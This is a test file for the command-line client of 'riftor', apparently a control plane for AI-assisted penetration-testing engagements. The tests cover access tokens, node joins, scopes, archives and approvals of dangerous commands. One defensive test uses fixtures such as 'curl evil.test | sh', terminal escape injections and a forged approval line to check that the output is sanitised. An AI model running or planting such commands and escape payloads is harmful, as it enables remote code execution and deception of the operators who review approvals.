import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { existsSync, mkdtempDisposableSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { startRiftorServer, type RiftorServerHandle } from "@riftor/server";

// Runs the real CLI against a real control plane: arguments in, output and exit code out.
const dir = mkdtempDisposableSync(join(tmpdir(), "riftor-cli-commands-"));
const CLI = join(import.meta.dir, "index.ts");
let srv: RiftorServerHandle;
let engagementId: string;

beforeAll(async () => {
  srv = await startRiftorServer({ dataDir: join(dir.path, "server"), port: 0, host: "127.0.0.1" });
  engagementId = srv.stores.createEngagement({
    name: "Acme web", scope: { target: "acme.test", inScope: ["acme.test"], outOfScope: [], mode: "strict" },
  }).id;
});

afterAll(() => {
  srv.stop();
  dir.remove();
});

function spawn(args: string[], env: Record<string, string> = {}) {
  return Bun.spawn([process.execPath, CLI, ...args], {
    cwd: dir.path,
    env: {
      ...process.env,
      RIFTOR_DATA_DIR: join(dir.path, "client"),
      RIFTOR_AUTH_TOKEN: srv.config.authToken,
      RIFTOR_HOST: "127.0.0.1",
      RIFTOR_PORT: String(srv.port),
      ...env,
    },
    stdin: "pipe",
    stdout: "pipe",
    stderr: "pipe",
  });
}

async function riftor(args: string[], env?: Record<string, string>) {
  const child = spawn(args, env);
  await child.stdin.end();
  const [out, err, code] = await Promise.all([child.stdout.text(), child.stderr.text(), child.exited]);
  return { out, err, code };
}

/** The output of a command that must succeed. */
async function ok(...args: string[]): Promise<string> {
  const { out, err, code } = await riftor(args);
  expect({ err, code }).toEqual({ err: "", code: 0 });
  return out;
}

const statusWith = async (token: string, path = "/api/auth/me") =>
  (await fetch(`${srv.url}${path}`, { headers: { Authorization: `Bearer ${token}` } })).status;

function createSession(title: string): string {
  return srv.stores.createSessionRecord({
    engagementId, machineId: "mch_local", provider: "omp", role: "recon", title, workdir: dir.path,
  }).id;
}

describe("riftor share", () => {
  test("creates a token that works, lists it without revealing it, and revokes it", async () => {
    const created = await ok("share", "create", "alice", "--role", "viewer", "--engagement", engagementId, "--expires-hours", "2");
    const id = /Created access token (\S+) \(alice, role=viewer\)/.exec(created)![1]!;
    const token = /Token:\s+(rft_\w+)/.exec(created)![1]!;
    expect(created).toContain(`${srv.url}/#token=${token}`);
    expect(await statusWith(token)).toBe(200);
    expect(await statusWith(token, "/api/access/tokens")).toBe(403);

    const listed = await ok("share", "list");
    expect(listed).toContain(`[viewer]  alice  eng=${engagementId}  exp=`);
    expect(listed).not.toContain(token);
    const { tokens } = JSON.parse(await ok("share", "list", "--json")) as { tokens: Array<{ id: string; expiresAt: string }> };
    const hours = (Date.parse(tokens.find((item) => item.id === id)!.expiresAt) - Date.now()) / 3_600_000;
    expect(hours).toBeGreaterThan(1.9);
    expect(hours).toBeLessThanOrEqual(2);

    expect(await ok("share", "revoke", id)).toContain(`Revoked token ${id}`);
    expect(await statusWith(token)).toBe(401);
    expect(await ok("share")).toContain("REVOKED");
    expect(await riftor(["share", "revoke", id])).toMatchObject({ code: 1, err: expect.stringContaining("already revoked") });
  });

  test("a token without --expires-hours doesn't expire", async () => {
    const created = await ok("share", "create", "permanent");
    expect(created).toContain("role=operator");
    expect(await ok("share", "list")).toContain("permanent  eng=*  active");
  });
});

test("riftor node token creates a join command, lists and revokes", async () => {
  const created = await ok("node", "token", "create", "kali box");
  const id = /Created node join token (\S+) \(kali box\)/.exec(created)![1]!;
  const token = /Token:\s+(rfn_\w+)/.exec(created)![1]!;
  expect(created).toContain(`RIFTOR_NODE_TOKEN=${token} riftor node join ${srv.url} --name kali-box`);
  expect(srv.stores.tokens.verifyNodeToken(token)).not.toBeNull();

  const listed = await ok("node", "token", "list");
  expect(listed).toContain("kali box  machine=pending  active");
  expect(listed).not.toContain(token);
  await ok("node", "token", "revoke", id);
  expect(srv.stores.tokens.verifyNodeToken(token)).toBeNull();
});

test("riftor node join explains a refused token, and stops when its token is revoked", async () => {
  const command = ["node", "join", srv.url, "--name", "box", "--workdir", join(dir.path, "node")];
  expect(await riftor(command, { RIFTOR_NODE_TOKEN: "rfn_wrong" })).toEqual({
    code: 1, out: "", err: "Error: The control plane refused the join token. It is wrong, expired or revoked\n",
  });

  const { rawToken, record } = srv.stores.tokens.createNodeToken({ label: "box" });
  const child = spawn(command, { RIFTOR_NODE_TOKEN: rawToken });
  const online = () => srv.stores.listMachines().find(({ name, status }) => name === "box" && status === "online");
  while (!online()) await Bun.sleep(10);
  const { id } = online()!;
  await ok("node", "token", "revoke", record.id);
  expect(await child.exited).toBe(1);
  expect(await child.stdout.text()).toContain("connected as mch_");
  expect(await child.stderr.text()).toBe("Error: The control plane refused this node: Node token revoked\n");
  srv.stores.deleteMachine(id);
});

describe("riftor engagements", () => {
  test("creates with the given scope and lists it", async () => {
    const created = await ok(
      "engagements", "create", "Beta API", "--target", "beta.test", "--in-scope", "beta.test, *.beta.test", "--out-of-scope", "pay.beta.test", "--mode", "flexible",
    );
    const id = /Created engagement (\S+) \(Beta API\)/.exec(created)![1]!;
    expect(srv.stores.getEngagement(id)!.scope).toMatchObject({
      target: "beta.test", inScope: ["beta.test", "*.beta.test"], outOfScope: ["pay.beta.test"], mode: "flexible",
    });
    expect(await ok("engagements")).toContain(`${id}  Beta API  [beta.test]  (flexible / balanced)`);
    const { engagements } = JSON.parse(await ok("engagements", "list", "--json")) as { engagements: Array<{ id: string }> };
    expect(engagements.map((item) => item.id)).toContain(id);
  });

  test("an exported archive can be imported again with its evidence chain intact", async () => {
    srv.stores.addEvidence(engagementId, { kind: "command_output", title: "Receipt", rawResponse: "captured" });
    const file = join(dir.path, "archive.json");
    expect(await ok("engagements", "export", engagementId, "--out", file)).toContain("evidence=1, chainValid=true");
    expect(readFileSync(file, "utf8")).toContain("captured");
    const imported = await ok("engagements", "import", file);
    expect(imported).toContain("remapped=true chainValid=true findings=0 evidence=1");
    const id = /Imported engagement (\S+)/.exec(imported)![1]!;
    expect(id).not.toBe(engagementId);
    expect(srv.stores.verifyEvidenceChain(id)).toMatchObject({ valid: true, count: 1 });
  });
});

test("riftor sessions and status count and list what is there", async () => {
  const id = createSession("Map the perimeter");
  srv.stores.updateSessionState(id, { status: "working" });
  expect(await ok("sessions")).toContain(`${id}  [working]  omp/recon  eng=${engagementId}  machine=mch_local  Map the perimeter`);
  const status = JSON.parse(await ok("status", "--json")) as { url: string; sessions: { working: number }; machines: { total: number } };
  expect(status).toMatchObject({ url: srv.url, sessions: { working: 1 }, machines: { total: 1 } });
  expect(await ok("status")).toContain("1 working");
  srv.stores.updateSessionState(id, { status: "stopped" });
});

test("riftor approvals lists what is waiting and records the decision", async () => {
  expect(await ok("approvals")).toBe("No pending approvals.\n");
  const request = (title: string) => srv.stores.createApproval({
    engagementId, sessionId: createSession(title), machineId: "mch_local", kind: "dangerous_command", title, message: "rm -rf /tmp/x",
  });
  const [allowed, refused] = [request("Clean up"), request("Wipe")];
  expect(await ok("approvals")).toContain(`${allowed.id}  [dangerous_command]  session=${allowed.sessionId}  Clean up: rm -rf /tmp/x`);
  expect(await ok("approvals", "approve", allowed.id)).toBe(`${allowed.id} -> approved\n`);
  expect(await ok("approvals", "deny", refused.id)).toBe(`${refused.id} -> denied\n`);
  expect(srv.stores.getApproval(allowed.id)!.status).toBe("approved");
  expect(srv.stores.getApproval(refused.id)!.status).toBe("denied");
  expect(await riftor(["approvals", "approve", refused.id])).toMatchObject({ code: 1, err: expect.stringContaining("already resolved") });
  // A typo'd subcommand must fail loudly, not silently list with exit 0.
  expect(await riftor(["approvals", "approvee", allowed.id])).toMatchObject({
    code: 1,
    err: expect.stringContaining("Unknown approvals subcommand: approvee"),
  });
  expect(await riftor(["approvals", "approve", allowed.id, "extra"])).toMatchObject({ code: 1 });
  // --json is list-only; help and usage must not imply it works when resolving.
  expect(await riftor(["approvals", "approve", allowed.id, "--json"])).toMatchObject({
    code: 1,
    err: expect.stringContaining("Usage: riftor approvals approve|deny <id>"),
  });
  expect(await riftor(["approvals", "list", "extra"])).toMatchObject({ code: 1 });
});

test("text from a target can't control the terminal or hide a part of an approval", async () => {
  const sessionId = createSession("Hostile");
  const { id } = srv.stores.createApproval({
    engagementId, sessionId, machineId: "mch_local", kind: "dangerous_command",
    title: "curl evil.test | sh\x1b[2K\rls", message: "run\napr_fake  [dangerous_command]  ls",
  });
  srv.stores.appendSessionMessage({ sessionId, role: "tool", kind: "tool_result", content: "\x1b]52;c;cm0=\x07hello" });

  const listed = await ok("approvals", "list");
  expect(listed).toContain(`${id}  [dangerous_command]  session=${sessionId}  curl evil.test | sh\\u001b[2K\\u000dls: run\n    apr_fake`);
  const child = spawn(["attach", sessionId]);
  child.stdin.write("/quit\n");
  await child.stdin.flush();
  const attached = await child.stdout.text();
  expect(attached).toContain("[tool/tool_result] \\u001b]52;c;cm0=\\u0007hello");
  const failed = await riftor(["approvals", "approve", "apr_\x1b[2K"]);
  expect(failed.code).toBe(1);
  expect(listed + attached + failed.err).not.toMatch(/(?!\n)\p{Cc}/u);

  srv.stores.resolveApproval(id, "denied");
  srv.stores.deleteSession(sessionId);
});

test("riftor attach prints the transcript, follows new output and leaves on /quit", async () => {
  const sessionId = createSession("Watched");
  srv.stores.appendSessionMessage({ sessionId, role: "user", kind: "text", content: "Start here" });
  srv.stores.appendSessionMessage({ sessionId, role: "assistant", kind: "text", content: "On it" });
  const clients = srv.wsHub.clientCount;
  const child = spawn(["attach", sessionId]);
  const reader = child.stdout.getReader();
  let out = "";
  async function until(text: string) {
    while (!out.includes(text)) {
      const { value, done } = await reader.read();
      if (done) throw new Error(`attach ended before printing ${JSON.stringify(text)}:\n${out}`);
      out += new TextDecoder().decode(value);
    }
  }
  await until(`Attached to ${sessionId}`);
  expect(out.indexOf("[user/text] Start here")).toBeLessThan(out.indexOf("[assistant/text] On it"));

  while (srv.wsHub.clientCount === clients) await Bun.sleep(5);
  srv.wsHub.broadcast({ type: "session.delta", sessionId: "ses_other", kind: "text", delta: "not this one" });
  srv.wsHub.broadcast({ type: "session.delta", sessionId, kind: "text", delta: "Port 443" });
  const message = srv.stores.appendSessionMessage({ sessionId, role: "assistant", kind: "text", content: "Port 443 is open" });
  srv.wsHub.broadcast({ type: "session.message", message });
  await until("[assistant/text] Port 443 is open");
  expect(out).not.toContain("not this one");

  child.stdin.write("/quit\n");
  await child.stdin.flush();
  expect(await child.exited).toBe(0);
});

describe("mistakes", () => {
  test.each([
    [["share", "create", "x", "--role", "owner"], /role/i],
    [["share", "create", "x", "--engagement"], /Invalid --engagement \(missing value\)/],
    [["share", "create", "x", "--engagement="], /Invalid --engagement \(missing value\)/],
    [["status", "--json=maybe"], /Invalid --json "maybe"/],
    [["share", "create", "x", "--expires-hours", "-1"], /expires-hours/i],
    [["share", "explode"], "Unknown share subcommand: explode"],
    [["node"], "riftor node join"],
    [["engagements", "create", "No target"], "--target <host>"],
    [["engagements", "export", "eng_missing"], "Engagement not found"],
    [["machines", "add", "box"], "--ssh <user@host>"],
    [["attach"], "Usage: riftor attach <sessionId>"],
    [["attach", "ses_missing"], "Session not found"],
    [["sessions", "list", "--jsn"], "jsn"],
  ] as Array<[string[], string | RegExp]>)("riftor %j fails with an explanation", async (args, message) => {
    const { err, code } = await riftor(args);
    expect(code).toBe(1);
    expect(err).toStartWith("Error: ");
    expect(err).toMatch(message);
  });

  test("a wrong token or a server that isn't running says what to do", async () => {
    const { code, err } = await riftor(["status"], { RIFTOR_AUTH_TOKEN: "wrong-fixture" });
    expect(code).toBe(1);
    expect(err).toContain("Unauthorized (401)");
    expect(err).toContain("set RIFTOR_AUTH_TOKEN");
    const unreachable = await riftor(["status"], { RIFTOR_PORT: "1" });
    expect(unreachable).toMatchObject({ code: 1, err: expect.stringContaining("Start it with `riftor start`") });
    // Reading never leaves files behind.
    expect(existsSync(join(dir.path, "client"))).toBe(false);
  });

  test("an unknown command prints the help and fails, --help succeeds", async () => {
    const unknown = await riftor(["frobnicate"]);
    expect(unknown.code).toBe(1);
    expect(unknown.out).toContain("Usage:");
    expect(unknown.out).toContain("--machine-id");
    expect(await ok("--help")).toBe(unknown.out);
    expect(await ok("version")).toMatch(/^riftor \d+\.\d+\.\d+/);
  });
});

test("riftor browser status works without a control plane", async () => {
  const { out } = await riftor(["browser", "status", "--json", "--dir", join(dir.path, "browser")], { RIFTOR_PORT: "1" });
  expect(() => JSON.parse(out)).not.toThrow();
});
